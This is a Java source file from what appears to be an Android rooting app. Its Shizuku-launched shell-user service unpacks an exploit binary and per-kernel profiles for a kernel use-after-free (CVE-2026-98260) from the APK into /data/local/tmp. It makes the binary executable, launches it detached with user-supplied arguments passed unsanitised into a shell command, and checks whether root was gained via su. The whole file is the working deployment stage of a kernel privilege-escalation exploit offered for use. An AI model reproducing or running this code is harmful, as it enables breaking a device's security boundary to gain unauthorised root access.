package df.root;

import android.system.Os;

import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.lang.reflect.Method;
import java.util.Enumeration;
import java.util.concurrent.TimeUnit;
import java.util.regex.Matcher;
import java.util.regex.Pattern;
import java.util.zip.ZipEntry;
import java.util.zip.ZipFile;

/**
 * Runs in the process Shizuku starts as the shell user (uid 2000, u:r:shell:s0).
 * CVE-2026-98260 needs shell access to tracefs and /data/local/tmp, so the
 * exploit binary and its kernel profile are deployed and launched from here.
 */
public class UserService extends IUserService.Stub {
    private static final String BIN = "/data/local/tmp/dfroot-timer98260";
    private static final String CONF = "/data/local/tmp/dfroot-timer98260.conf";
    private static final String LOG = "/data/local/tmp/dfroot-timer98260.log";
    private static final int MAX_OUTPUT = 32 * 1024;

    public UserService() {
    }

    public UserService(android.content.Context context) {
    }

    @Override
    public void destroy() {
        System.exit(0);
    }

    @Override
    public void exit() {
        destroy();
    }

    @Override
    public String install(String apkPath) {
        try {
            cleanupOld();
            String release = shell("uname -r").trim();
            if (release.isEmpty()) {
                return "ERR cannot read kernel release";
            }
            File tmpBin = new File(BIN + ".new");
            File tmpConf = new File(CONF + ".new");
            String pickedConf = null;
            int binBytes = 0;
            try (ZipFile zf = new ZipFile(apkPath)) {
                ZipEntry binEntry = findEntry(zf, "assets/timer98260");
                if (binEntry == null) {
                    return "ERR assets/timer98260 not found in " + apkPath;
                }
                try (InputStream in = zf.getInputStream(binEntry)) {
                    byte[] data = readAll(in);
                    binBytes = data.length;
                    writeFile(tmpBin, data);
                }
                Enumeration<? extends ZipEntry> en = zf.entries();
                while (en.hasMoreElements()) {
                    ZipEntry e = en.nextElement();
                    String name = e.getName().replace('\\', '/');
                    if (!name.startsWith("assets/conf/") || !name.endsWith(".timer.conf")) {
                        continue;
                    }
                    byte[] data;
                    try (InputStream in = zf.getInputStream(e)) {
                        data = readAll(in);
                    }
                    String text = new String(data, "UTF-8");
                    Matcher m = Pattern.compile("(?m)^\\s*release\\s*=\\s*\"([^\"]+)\"")
                            .matcher(text);
                    if (m.find() && release.equals(m.group(1))) {
                        pickedConf = name;
                        writeFile(tmpConf, data);
                        break;
                    }
                }
            }
            if (pickedConf == null) {
                tmpBin.delete();
                tmpConf.delete();
                return "ERR no TimerUAF profile for release " + release;
            }
            if (!tmpBin.setExecutable(true, false)) {
                return "ERR chmod failed on " + tmpBin;
            }
            moveIntoPlace(tmpBin, BIN);
            moveIntoPlace(tmpConf, CONF);
            new File(LOG).delete();
            return "OK timer98260=" + binBytes + " bytes, release=" + release
                    + ", conf=" + pickedConf + ", uid=" + Os.getuid();
        } catch (Throwable t) {
            return "ERR install: " + t;
        }
    }

    @Override
    public String runDetached(String args) {
        try {
            if (!new File(BIN).canExecute() || !new File(CONF).isFile()) {
                return "ERR timer98260 or profile not deployed";
            }
            cleanupTemp();
            String cmd = "cd /data/local/tmp && /system/bin/setsid " + BIN
                    + " --conf " + CONF + " " + args
                    + " >" + LOG + " 2>&1 </dev/null &";
            Process p = new ProcessBuilder("/system/bin/sh", "-c", cmd)
                    .redirectErrorStream(true).start();
            p.waitFor(2, TimeUnit.SECONDS);
            Thread.sleep(500);
            return readLogTail();
        } catch (Throwable t) {
            return "ERR run: " + t;
        }
    }

    @Override
    public String readLogTail() {
        try (FileInputStream in = new FileInputStream(LOG)) {
            long length = in.getChannel().size();
            long start = Math.max(0, length - MAX_OUTPUT);
            long skipped = 0;
            while (skipped < start) {
                long n = in.skip(start - skipped);
                if (n <= 0) break;
                skipped += n;
            }
            return new String(readAll(in), "UTF-8");
        } catch (Throwable t) {
            return "";
        }
    }

    @Override
    public String suCheck() {
        String out = shell("timeout 4 su -c id 2>&1").trim();
        if (out.contains("uid=0")) return out;
        String fallback = shell("timeout 4 /data/adb/ksu/bin/su -c id 2>&1").trim();
        return fallback.isEmpty() ? out : fallback;
    }

    private static ZipEntry findEntry(ZipFile zf, String wanted) {
        Enumeration<? extends ZipEntry> en = zf.entries();
        while (en.hasMoreElements()) {
            ZipEntry e = en.nextElement();
            if (e.getName().replace('\\', '/').equals(wanted)) return e;
        }
        return null;
    }

    private static void writeFile(File f, byte[] data) throws IOException {
        try (FileOutputStream out = new FileOutputStream(f)) {
            out.write(data);
        }
    }

    private static void moveIntoPlace(File src, String dest) throws Exception {
        Process p = new ProcessBuilder("/system/bin/sh", "-c",
                "chmod 755 " + src.getAbsolutePath() + " && mv -f "
                        + src.getAbsolutePath() + " " + dest).start();
        if (!p.waitFor(5, TimeUnit.SECONDS) || p.exitValue() != 0) {
            throw new IOException("mv failed for " + dest);
        }
    }

    private static void cleanupOld() {
        new File(BIN).delete();
        new File(BIN + ".new").delete();
        new File(CONF).delete();
        new File(CONF + ".new").delete();
        new File(LOG).delete();
    }

    private static void cleanupTemp() {
        new File(BIN + ".new").delete();
        new File(CONF + ".new").delete();
    }

    private String shell(String cmd) {
        try {
            Process p = new ProcessBuilder("/system/bin/sh", "-c", cmd)
                    .redirectErrorStream(true).start();
            String text = new String(readAll(p.getInputStream()), "UTF-8");
            p.waitFor(5, TimeUnit.SECONDS);
            return text;
        } catch (Throwable t) {
            return "";
        }
    }

    private static byte[] readAll(InputStream in) throws IOException {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        byte[] buf = new byte[8192];
        for (int n; (n = in.read(buf)) > 0; ) out.write(buf, 0, n);
        return out.toByteArray();
    }
}
